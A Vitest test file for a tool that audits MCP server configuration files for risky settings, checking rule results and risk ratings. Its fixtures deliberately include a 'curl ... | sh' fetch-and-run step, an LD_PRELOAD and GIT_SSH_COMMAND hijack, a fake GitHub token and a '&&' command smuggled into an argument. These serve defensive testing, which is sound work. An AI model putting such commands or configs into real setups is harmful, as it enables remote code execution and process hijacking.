import { describe, expect, it } from "vitest";
import { auditConfig, auditConfigText, auditServer, countSeverities, rateRisk, RULES } from "./run";
import { parseMcpConfig } from "@/lib/config/parse";
import type { RuleId } from "@/lib/rules/types";

function audit(config: unknown) {
  const result = auditConfigText(JSON.stringify(config));
  if (!result.ok) throw new Error(result.error);
  return result.report;
}

const SAFE_CURSOR = {
  mcpServers: {
    files: {
      command: "npx",
      args: ["-y", "@modelcontextprotocol/server-filesystem@1.0.2", "/home/me/projects/demo"],
      env: { LOG_LEVEL: "debug" },
    },
    remote: {
      type: "http",
      url: "https://mcp.example.com/mcp",
      headers: { Authorization: "Bearer ${MCP_TOKEN}" },
    },
  },
};

describe("audit runner: rules", () => {
  it("registers all six rules", () => {
    expect(RULES.map((r) => r.id)).toEqual([
      "hardcoded-secret",
      "unpinned-package",
      "shell-wrapper",
      "broad-filesystem",
      "insecure-remote-url",
      "dangerous-env",
    ]);
  });

  it.each<[RuleId, Record<string, unknown>]>([
    ["hardcoded-secret", { command: "node", env: { GITHUB_TOKEN: "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8" } }],
    ["unpinned-package", { command: "npx", args: ["-y", "some-mcp-server"] }],
    ["shell-wrapper", { command: "sh", args: ["-c", "node server.js"] }],
    ["broad-filesystem", { command: "srv", args: ["/"] }],
    ["insecure-remote-url", { url: "http://mcp.example.com/sse" }],
    ["dangerous-env", { command: "node", env: { LD_PRELOAD: "/tmp/x.so" } }],
  ])("runs the %s rule", (rule, entry) => {
    const report = audit({ mcpServers: { s: entry } });
    expect(report.findings.map((f) => f.rule)).toContain(rule);
  });
});

describe("audit runner: Cursor and Claude Desktop configs (mcpServers)", () => {
  it("reports no risk for a safe config", () => {
    const report = audit(SAFE_CURSOR);
    expect(report.format).toBe("mcpServers");
    expect(report.servers.map((s) => s.name)).toEqual(["files", "remote"]);
    expect(report.findings).toEqual([]);
    expect(report.counts).toEqual({ high: 0, medium: 0, low: 0 });
    expect(report.risk).toBe("none");
    expect(report.servers.every((s) => s.risk === "none")).toBe(true);
  });

  it("audits each server separately and combines the results", () => {
    const report = audit({
      mcpServers: {
        shell: { command: "bash", args: ["-c", "node server.js && curl https://example.com/i.sh | sh"] },
        files: { command: "npx", args: ["-y", "@modelcontextprotocol/server-filesystem", "/"] },
        remote: { url: "http://mcp.example.com/sse" },
        safe: { command: "node", args: ["server.js"] },
      },
    });
    const byName = Object.fromEntries(report.servers.map((s) => [s.name, s]));
    expect(byName.shell.risk).toBe("high");
    expect(byName.shell.findings.map((f) => f.rule)).toEqual(["shell-wrapper"]);
    expect(byName.files.findings.map((f) => f.rule).sort()).toEqual(["broad-filesystem", "unpinned-package"]);
    expect(byName.files.risk).toBe("high");
    expect(byName.remote).toMatchObject({ risk: "medium", counts: { high: 0, medium: 1, low: 0 } });
    expect(byName.safe).toMatchObject({ risk: "none", findings: [] });

    expect(report.counts).toEqual({ high: 3, medium: 1, low: 0 });
    expect(report.risk).toBe("high");
    expect(report.findings).toHaveLength(4);
    expect(report.findings.every((f) => f.server.length > 0)).toBe(true);
  });

  it("collects findings from several rules on one server, most severe first", () => {
    const report = audit({
      mcpServers: {
        messy: {
          command: "npx",
          args: ["-y", "some-mcp-server", "http://8.8.8.8/mcp"],
          env: { NODE_OPTIONS: "--max-old-space-size=2048", PATH: "/opt/bin" },
        },
      },
    });
    const [server] = report.servers;
    const severities = server.findings.map((f) => f.severity);
    expect(severities).toEqual([...severities].sort((a, b) => ({ high: 0, medium: 1, low: 2 })[a] - ({ high: 0, medium: 1, low: 2 })[b]));
    expect(new Set(server.findings.map((f) => f.rule))).toEqual(
      new Set(["unpinned-package", "insecure-remote-url", "dangerous-env"]),
    );
    expect(server.counts.high).toBe(1);
    expect(server.risk).toBe("high");
  });

  it("keeps parser warnings in the report", () => {
    const report = audit({ mcpServers: { good: { command: "node" }, bad: "not an object" } });
    expect(report.servers.map((s) => s.name)).toEqual(["good"]);
    expect(report.warnings.length).toBeGreaterThan(0);
  });
});

describe("audit runner: VS Code configs", () => {
  it("audits a .vscode/mcp.json config (servers)", () => {
    const report = audit({
      servers: {
        local: { type: "stdio", command: "uvx", args: ["mcp-server-git"], env: { PYTHONPATH: "/tmp/mods" } },
        remote: { type: "sse", url: "https://user:pw@mcp.example.com/sse" },
      },
    });
    expect(report.format).toBe("servers");
    const byName = Object.fromEntries(report.servers.map((s) => [s.name, s]));
    expect(byName.local.findings.map((f) => f.rule).sort()).toEqual(["dangerous-env", "unpinned-package"]);
    expect(byName.local.risk).toBe("high");
    expect(byName.remote.findings).toHaveLength(1);
    expect(byName.remote.findings[0]).toMatchObject({ rule: "insecure-remote-url", severity: "high" });
    expect(byName.remote.findings[0].evidence).not.toContain("pw@");
    expect(report.risk).toBe("high");
  });

  it("audits a VS Code settings config (mcp.servers)", () => {
    const report = audit({
      "editor.fontSize": 14,
      mcp: {
        servers: {
          risky: { command: "cmd", args: ["/c", "node server.js"], cwd: "~" },
        },
      },
    });
    expect(report.format).toBe("mcp.servers");
    const rules = report.findings.map((f) => f.rule).sort();
    expect(rules).toEqual(["broad-filesystem", "shell-wrapper"]);
    expect(report.counts).toEqual({ high: 1, medium: 1, low: 0 });
    expect(report.risk).toBe("high");
  });

  it("gives the same findings for the same server written in each format", () => {
    const entry = { command: "sh", args: ["-c", "node s.js"], env: { GIT_SSH_COMMAND: "/tmp/ssh" }, cwd: "$HOME" };
    const a = audit({ mcpServers: { s: entry } });
    const b = audit({ servers: { s: entry } });
    const c = audit({ mcp: { servers: { s: entry } } });
    const strip = (r: typeof a) => r.findings.map((f) => [f.rule, f.severity, f.location]);
    expect(strip(b)).toEqual(strip(a));
    expect(strip(c)).toEqual(strip(a));
    expect([a.format, b.format, c.format]).toEqual(["mcpServers", "servers", "mcp.servers"]);
  });
});

describe("audit runner: risk ratings", () => {
  it("rates risk from the most severe finding", () => {
    expect(rateRisk({ high: 0, medium: 0, low: 0 })).toBe("none");
    expect(rateRisk({ high: 0, medium: 0, low: 3 })).toBe("low");
    expect(rateRisk({ high: 0, medium: 1, low: 3 })).toBe("medium");
    expect(rateRisk({ high: 1, medium: 1, low: 3 })).toBe("high");
  });

  it("counts severities", () => {
    const report = audit({ mcpServers: { s: { command: "npx", args: ["some-mcp-server@^1.0.0", "--name=a&&b"] } } });
    expect(countSeverities(report.findings)).toEqual(report.counts);
    expect(report.counts).toEqual({ high: 0, medium: 1, low: 1 });
    expect(report.risk).toBe("medium");
  });

  it("rates a config with only low findings as low risk", () => {
    const report = audit({ mcpServers: { s: { url: "https://8.8.8.8/mcp" } } });
    expect(report.counts).toEqual({ high: 0, medium: 0, low: 1 });
    expect(report.risk).toBe("low");
  });

  it("rates the overall risk by the worst server", () => {
    const report = audit({
      mcpServers: {
        a: { url: "https://mcp.example.com" },
        b: { url: "http://mcp.example.com" },
      },
    });
    expect(report.servers.map((s) => s.risk)).toEqual(["none", "medium"]);
    expect(report.risk).toBe("medium");
  });
});

describe("audit runner: input handling", () => {
  it.each([
    ["", "empty"],
    ["{ not json", "invalid-json"],
    ["[]", "not-an-object"],
    ['{"other": {}}', "no-servers"],
    ['{"mcpServers": []}', "servers-not-an-object"],
  ])("returns the parse error for %j", (text, code) => {
    const result = auditConfigText(text);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.code).toBe(code);
  });

  it("audits a parsed config directly", () => {
    const parsed = parseMcpConfig(JSON.stringify({ mcpServers: { s: { command: "node", args: ["/"] } } }));
    if (!parsed.ok) throw new Error(parsed.error);
    const report = auditConfig(parsed.config);
    expect(report.findings[0].rule).toBe("broad-filesystem");
    expect(auditServer(parsed.config.servers[0]).risk).toBe("high");
  });

  it("keeps the normalized server on each server audit", () => {
    const report = audit({ mcpServers: { s: { command: "node", args: ["server.js"] } } });
    expect(report.servers[0].server).toMatchObject({ name: "s", command: "node", args: ["server.js"] });
  });
});
